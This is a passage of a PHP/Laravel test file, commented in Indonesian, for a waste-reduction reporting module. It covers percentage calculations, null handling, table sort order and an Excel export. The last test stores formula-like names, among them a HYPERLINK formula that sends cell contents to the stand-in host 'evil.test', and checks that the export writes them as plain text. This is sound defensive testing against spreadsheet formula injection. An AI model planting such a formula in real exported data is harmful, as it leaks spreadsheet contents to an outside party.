        $this->assertEquals(-50.0, $data['kelurahan']->firstWhere('desa', 'Desa Minus')->persen);
        $this->assertEquals(-50.0, $data['kelompok']->firstWhere('nama_pt', 'Univ Minus')->persen_pt);
        $this->assertSame('merah', $data['kelompok']->firstWhere('nama_pt', 'Univ Minus')->klaster_pt);
        // Total gabungan ikut rumus rasio total: 1 - (255 + 6) / (300 + 4)
        $this->assertEquals(round((1 - 261 / 304) * 100, 2), $data['total_keseluruhan']->persen_pengurangan);

        // Klaster PT halaman Rekap Sampah ikut rumus baru; negatif paling bawah sebelum null
        $klasterPt = app(PenguranganSampahService::class)->klasterPt(['bulan' => $this->bulan]);
        $this->assertEquals(-50.0, $klasterPt[$pt->npsn]->persen);
        $this->assertSame('merah', $klasterPt[$pt->npsn]->klaster);
        $this->assertSame([25.0, 15.0, 5.0, -50.0], array_map('floatval', $klasterPt->pluck('persen')->values()->all()));

        $this->get('login/laporan?kecamatan='.$kec->id_kecamatan.'&desa='.$desa->id_desa)->assertOk()->assertSee('-50,00%');
        $rows = (new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])))->array();
        $this->assertContains(['Kota Minus', -0.5, 'Merah'], $rows);
        $this->assertContains(['Desa Minus', -0.5, 'Merah'], $rows);
    }

    // QA: koefisien lokasi kosong atau jiwa kosong/0 -> persen null ("-"), bukan 0 / 100
    public function test_qa_koefisien_atau_jiwa_kosong_persen_null(): void
    {
        $tanpaKoef = LokasiProgram::factory()->create(['nama_lokasi' => 'Kota Tanpa Koef', 'koefisien_timbulan_sampah' => null]);
        $koefNol = LokasiProgram::factory()->create(['nama_lokasi' => 'Kota Koef Nol', 'koefisien_timbulan_sampah' => 0]);
        $berKoef = LokasiProgram::factory()->create(['nama_lokasi' => 'Kota Tanpa Jiwa', 'koefisien_timbulan_sampah' => 0.5]);
        $kec = Kecamatan::factory()->create(['kecamatan' => 'Kec Kosong']);
        $pt = Satuanpendidikan::factory()->create(['nm_lemb' => 'Univ Kosong']);
        foreach ([[$tanpaKoef, 'Desa K1', 10], [$koefNol, 'Desa K2', 10], [$berKoef, 'Desa K3', null], [$berKoef, 'Desa K4', 0]] as [$lokasi, $nama, $jiwa]) {
            $desa = Desa::factory()->create(['id_kecamatan' => $kec->id_kecamatan, 'desa' => $nama]);
            $mhs = Mahasiswa::factory()->create(['kodept' => $pt->npsn, 'location_program' => $lokasi->id]);
            Mahasiswa_lokasi::create(['tahun' => (int) date('Y'), 'id_mahasiswa' => $mhs->id_mahasiswa, 'id_desa' => $desa->id_desa, 'user_in_up' => $mhs->email]);
            $this->logMentah($mhs, $this->bulan, 3.0, $jiwa);
        }

        $sampah = app(PenguranganSampahService::class);
        $data = $this->publik(['id_kecamatan' => $kec->id_kecamatan]);
        foreach (['Kota Tanpa Koef', 'Kota Koef Nol', 'Kota Tanpa Jiwa'] as $nama) {
            $lok = $data['kecamatan']->firstWhere('nama_lokasi', $nama);
            $this->assertNotNull($lok, $nama);
            $this->assertNull($lok->persen, $nama);
            $this->assertNull($lok->klaster, $nama);
        }
        foreach (['Desa K1', 'Desa K2', 'Desa K3', 'Desa K4'] as $nama) {
            $this->assertNull($data['kelurahan']->firstWhere('desa', $nama)->persen, $nama);
        }
        $this->assertNull($sampah->totalPer('kodept', ['bulan' => $this->bulan])[$pt->npsn]->persen_pengurangan);
        $klasterPt = $sampah->klasterPt(['bulan' => $this->bulan]);
        $this->assertNull($klasterPt[$pt->npsn]->persen);
        $this->assertNull($klasterPt[$pt->npsn]->klaster);
        // Total keseluruhan tidak terpengaruh baris tanpa koef/jiwa: tetap 15%
        $this->assertEquals(15.0, $data['total_keseluruhan']->persen_pengurangan);

        // Filter PT yang seluruh datanya tanpa koef/jiwa: total null, tidak error
        $total = $sampah->total(['bulan' => $this->bulan, 'kodept' => $pt->npsn]);
        $this->assertNull($total->persen_penurunan_timbulan);
        $this->assertNull($total->persen_pengurangan);
        $this->assertEquals(12.0, $total->total_dihasilkan);

        $rows = (new CapaianProgramSheet($sampah->capaianProgram(['bulan' => $this->bulan])))->array();
        $this->assertContains(['Kota Tanpa Koef', '-', '-'], $rows);
        $this->assertContains(['Desa K3', '-', '-'], $rows);
    }

    private const SORT_KECAMATAN = '//table[thead/tr/th[2][normalize-space()="Kecamatan"]]';

    private const SORT_KELURAHAN = '//table[thead/tr/th[2][normalize-space()="Kelurahan/Desa"]]';

    private const SORT_PTS = '//table[contains(@class,"table-pts")][thead/tr/th[2][normalize-space()="PTS"]]';

    public function test_capaian_tables_are_sortable_with_fixed_group_and_follow_detail_rows(): void
    {
        $html = $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa)->assertOk()->getContent();
        $xpath = $this->xpathOf($html);

        $kecamatan = $this->findTable($xpath, self::SORT_KECAMATAN);
        $this->assertSortableHeader($xpath, $kecamatan, [1 => 'text', 2 => 'num', 3 => 'num']);
        $grup = $this->bodyRows($xpath, $kecamatan, '[contains(@class,"capaian-lokasi")]');
        $this->assertCount(2, $grup);
        foreach ($grup as $tr) {
            $this->assertTrue($tr->hasAttribute('data-sort-fixed'), 'Header grup lokasi harus data-sort-fixed');
        }
        $dataKec = $this->bodyRows($xpath, $kecamatan, '[not(@data-sort-fixed)]');
        $this->assertCount(2, $dataKec);
        foreach ($dataKec as $tr) {
            $this->assertSame(1, $xpath->query('./td[1][@data-sort-no]', $tr)->length, 'Kolom No harus data-sort-no');
            $this->assertMatchesRegularExpression('/^-?\d+(\.\d+)?$/', $xpath->query('./td[3]', $tr)->item(0)->getAttribute('data-sort-value'));
        }

        $kelurahan = $this->findTable($xpath, self::SORT_KELURAHAN);
        $this->assertSortableHeader($xpath, $kelurahan, [1 => 'text', 3 => 'num', 4 => 'num', 5 => 'num', 6 => 'num']);
        $this->assertCount(2, $this->bodyRows($xpath, $kelurahan, '[td[1][@data-sort-no]]'));

        $pts = $this->findTable($xpath, self::SORT_PTS);
        $this->assertSortableHeader($xpath, $pts, [1 => 'text', 2 => 'text', 3 => 'num', 4 => 'num', 5 => 'num', 6 => 'num']);
        $utama = $this->bodyRows($xpath, $pts, '[not(@data-sort-follow)]');
        $detail = $this->bodyRows($xpath, $pts, '[starts-with(@id,"detail-")]');
        $this->assertCount(2, $utama);
        $this->assertCount(2, $detail);
        foreach ($detail as $tr) {
            $this->assertTrue($tr->hasAttribute('data-sort-follow'), 'Baris detail PTS harus data-sort-follow');
            $prev = $xpath->query('./preceding-sibling::tr[1]', $tr)->item(0);
            $this->assertNotNull($prev);
            $this->assertFalse($prev->hasAttribute('data-sort-follow') || $prev->hasAttribute('data-sort-fixed'), 'Baris detail harus tepat setelah baris PTS-nya');
            $this->assertSame(1, $xpath->query('.//button[@data-detail-toggle="'.$tr->getAttribute('id').'"]', $prev)->length);
            $this->assertSame(0, $xpath->query('.//table[@data-sortable]', $tr)->length, 'Tabel detail di dalam baris tidak boleh sortable');
        }
        // Univ Tanpa Data: persen null -> nilai kosong (diletakkan di akhir oleh JS)
        $tanpaData = $xpath->query('./tbody/tr[td[2][normalize-space()="Univ Tanpa Data"]]/td[6]', $pts)->item(0);
        $this->assertSame('', $tanpaData->getAttribute('data-sort-value'));
    }

    public function test_capaian_empty_state_rows_are_sort_fixed(): void
    {
        $desaKosong = Desa::factory()->create(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'desa' => 'Desa Kosong']);
        $html = $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$desaKosong->id_desa.'&klaster=merah')
            ->assertOk()->getContent();
        $xpath = $this->xpathOf($html);

        foreach ([self::SORT_KECAMATAN, self::SORT_KELURAHAN, self::SORT_PTS] as $query) {
            $rows = $this->bodyRows($xpath, $this->findTable($xpath, $query));
            $this->assertCount(1, $rows, $query);
            $this->assertTrue($rows[0]->hasAttribute('data-sort-fixed'), "Baris empty-state harus data-sort-fixed: {$query}");
        }
    }

    /**
     * Fixture urutan default (persen DESC, null akhir, seri -> nama natural case-insensitive); urutan nama selalu berbeda.
     * Lokasi Zeta (36,67%) di atas Kota Alfa (20%) & Kabupaten Beta (5%).
     * Kec Zulu 42% > Kec Able 10% > Kec Aaa (hanya data bulan lain, null).
     * Kec Zulu: Desa Zenit 50% > Desa 2 = desa 10 = 30% (seri) > Desa Akhir (null).
     * PTS Desa Zenit: Univ Z 90% > Univ 9 = univ 10 = 30% (seri) > Univ Kosong (ketua tanpa data, null).
     */
    private function wilayahUrutan(): void
    {
        $lain = now()->subMonths(2)->format('Y-m');
        $this->d['lokasiZ'] = $lokasi = LokasiProgram::factory()->create(['nama_lokasi' => 'Lokasi Zeta', 'koefisien_timbulan_sampah' => 1]);
        foreach (['kecZulu' => 'Kec Zulu', 'kecAble' => 'Kec Able', 'kecAaa' => 'Kec Aaa'] as $key => $nama) {
            $this->d[$key] = Kecamatan::factory()->create(['kecamatan' => $nama]);
        }
        $desa = fn (string $kec, string $nama) => Desa::factory()->create(['id_kecamatan' => $this->d[$kec]->id_kecamatan, 'desa' => $nama]);
        $this->d['desaZenit'] = $desa('kecZulu', 'Desa Zenit');

        $this->ketua('z', 'Univ Z', $lokasi, $this->d['desaZenit'], 90);
        $this->ketua('n10', 'univ 10', $lokasi, $this->d['desaZenit'], 30);
        $this->ketua('n9', 'Univ 9', $lokasi, $this->d['desaZenit'], 30);
        $this->ketua('zkosong', 'Univ Kosong', $lokasi, $this->d['desaZenit'], null);

        $pt = Satuanpendidikan::factory()->create(['nm_lemb' => 'Univ Urut']);
        $this->pengisi($pt, $lokasi, $desa('kecZulu', 'desa 10'), $this->bulan, 30);
        $this->pengisi($pt, $lokasi, $desa('kecZulu', 'Desa 2'), $this->bulan, 30);
        $this->pengisi($pt, $lokasi, $desa('kecZulu', 'Desa Akhir'), $lain, 80);
        $this->pengisi($pt, $lokasi, $desa('kecAble', 'Desa Able'), $this->bulan, 10);
        $this->pengisi($pt, $lokasi, $desa('kecAaa', 'Desa Lama'), $lain, 70);
    }

    public function test_capaian_lokasi_and_kecamatan_default_order_by_persen_desc_null_last(): void
    {
        $this->wilayahUrutan();
        $lokasi = $this->publik()['kecamatan'];

        $this->assertSame(['Lokasi Zeta', 'Kota Alfa', 'Kabupaten Beta'], $lokasi->pluck('nama_lokasi')->all());
        $this->assertEqualsWithDelta(36.67, $lokasi[0]->persen, 0.01);
        $zeta = $lokasi[0]->kecamatan;
        $this->assertSame(['Kec Zulu', 'Kec Able', 'Kec Aaa'], $zeta->pluck('kecamatan')->all());
        $this->assertEquals([42.0, 10.0], $zeta->take(2)->pluck('persen')->map(fn ($p) => round((float) $p, 2))->all());
        $this->assertNull($zeta[2]->persen);

        // Urutan render sama (header grup lokasi = th, baris kecamatan = td[2])
        $xpath = $this->xpathOf($this->get('login/laporan?bulan='.$this->bulan)->assertOk()->getContent());
        $tabel = $this->findTable($xpath, self::SORT_KECAMATAN);
        $render = array_map(fn ($tr) => $xpath->evaluate('normalize-space((./th[1]|./td[2])[1])', $tr), $this->bodyRows($xpath, $tabel));
        $this->assertSame(['Lokasi Zeta', 'Kec Zulu', 'Kec Able', 'Kec Aaa', 'Kota Alfa', 'Kec Alfa', 'Kabupaten Beta', 'Kec Beta'], $render);
    }

    public function test_capaian_kelurahan_default_order_tie_by_natural_case_insensitive_name_and_null_last(): void
    {
        $this->wilayahUrutan();
        $kelurahan = $this->publik(['id_kecamatan' => $this->d['kecZulu']->id_kecamatan])['kelurahan'];

        // strcmp: Desa 2 < Desa Akhir < Desa Zenit < desa 10; strcasecmp: desa 10 < Desa 2
        $this->assertSame(['Desa Zenit', 'Desa 2', 'desa 10', 'Desa Akhir'], $kelurahan->pluck('desa')->all());
        $this->assertEquals([50.0, 30.0, 30.0], $kelurahan->take(3)->pluck('persen')->map(fn ($p) => round((float) $p, 2))->all());
        $this->assertNull($kelurahan[3]->persen);

        $xpath = $this->xpathOf($this->get('login/laporan?bulan='.$this->bulan.'&kecamatan='.$this->d['kecZulu']->id_kecamatan)->assertOk()->getContent());
        $tabel = $this->findTable($xpath, self::SORT_KELURAHAN);
        $render = array_map(fn ($tr) => $xpath->evaluate('normalize-space(./td[2])', $tr), $this->bodyRows($xpath, $tabel, '[td[1][@data-sort-no]]'));
        $this->assertSame(['Desa Zenit', 'Desa 2', 'desa 10', 'Desa Akhir'], $render);
    }

    public function test_capaian_pts_default_order_by_persen_pt_tie_by_name_and_null_last(): void
    {
        $this->wilayahUrutan();
        $kelompok = $this->publik(['id_kecamatan' => $this->d['kecZulu']->id_kecamatan, 'id_desa' => $this->d['desaZenit']->id_desa])['kelompok'];

        $this->assertSame(['Univ Z', 'Univ 9', 'univ 10', 'Univ Kosong'], $kelompok->pluck('nama_pt')->all());
        $this->assertEquals([90.0, 30.0, 30.0], $kelompok->take(3)->pluck('persen_pt')->map(fn ($p) => round((float) $p, 2))->all());
        $this->assertNull($kelompok[3]->persen_pt);

        $xpath = $this->xpathOf($this->get('login/laporan?kecamatan='.$this->d['kecZulu']->id_kecamatan.'&desa='.$this->d['desaZenit']->id_desa)->assertOk()->getContent());
        $tabel = $this->findTable($xpath, self::SORT_PTS);
        $render = array_map(fn ($tr) => $xpath->evaluate('normalize-space(./td[2])', $tr), $this->bodyRows($xpath, $tabel, '[not(@data-sort-follow)]'));
        $this->assertSame(['Univ Z', 'Univ 9', 'univ 10', 'Univ Kosong'], $render);
    }

    public function test_export_capaian_program_rows_follow_capaian_default_order(): void
    {
        $this->wilayahUrutan();
        $rows = (new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])))->array();

        $this->assertSame([
            'Lokasi Zeta', 'Kec Zulu', 'Desa Zenit', 'Desa 2', 'desa 10', 'Desa Akhir', 'Kec Able', 'Desa Able', 'Kec Aaa', 'Desa Lama', null,
            'Kota Alfa', 'Kec Alfa', 'Desa Satu', 'Desa Tiga', null,
            'Kabupaten Beta', 'Kec Beta', 'Desa Dua',
        ], array_column(array_slice($rows, 2), 0));
        $baris = collect(array_slice($rows, 2))->filter(fn ($r) => $r[0])->keyBy(0);
        $this->assertSame(['Desa Akhir', '-', '-'], $baris['Desa Akhir']);
        $this->assertSame(['Kec Aaa', '-', '-'], $baris['Kec Aaa']);
    }

    public function test_public_export_writes_formula_like_names_as_text(): void
    {
        $hyperlink = '=HYPERLINK("http://evil.test/?x="&A1,"Klik")';
        $this->d['lokasiB']->update(['nama_lokasi' => '=2+2']);
        $this->d['kecA']->update(['kecamatan' => '=1+1']);
        $this->d['desaA']->update(['desa' => $hyperlink]);
        $this->d['desaB']->update(['desa' => '=1+1']);
        Cache::flush();

        // Export publik tanpa login
        $response = $this->get('login/laporan/export?bulan='.$this->bulan)->assertOk()->assertDownload('capaian-program-'.$this->bulan.'.xlsx');
        $ws = \PhpOffice\PhpSpreadsheet\IOFactory::load($response->baseResponse->getFile()->getPathname())->getActiveSheet();

        $nama = [];
        foreach ($ws->getRowIterator(3) as $row) {
            foreach ($row->getCellIterator('A', 'C') as $cell) {
                $this->assertNotSame(\PhpOffice\PhpSpreadsheet\Cell\DataType::TYPE_FORMULA, $cell->getDataType(), $cell->getCoordinate());
            }
            $a = $ws->getCell('A'.$row->getRowIndex());
            if ($a->getValue() !== null) {
                $nama[$a->getValue()] = [$a->getDataType(), $ws->getCell('B'.$row->getRowIndex())->getDataType()];
            }
        }

        foreach (['=2+2', '=1+1', $hyperlink] as $teks) {
            $this->assertArrayHasKey($teks, $nama, $teks);
            $this->assertSame(\PhpOffice\PhpSpreadsheet\Cell\DataType::TYPE_STRING, $nama[$teks][0], $teks);
        }
        // Persen tetap numerik
        $this->assertSame(\PhpOffice\PhpSpreadsheet\Cell\DataType::TYPE_NUMERIC, $nama['=1+1'][1]);
        $this->assertSame(\PhpOffice\PhpSpreadsheet\Cell\DataType::TYPE_NUMERIC, $nama[$hyperlink][1]);
    }
}
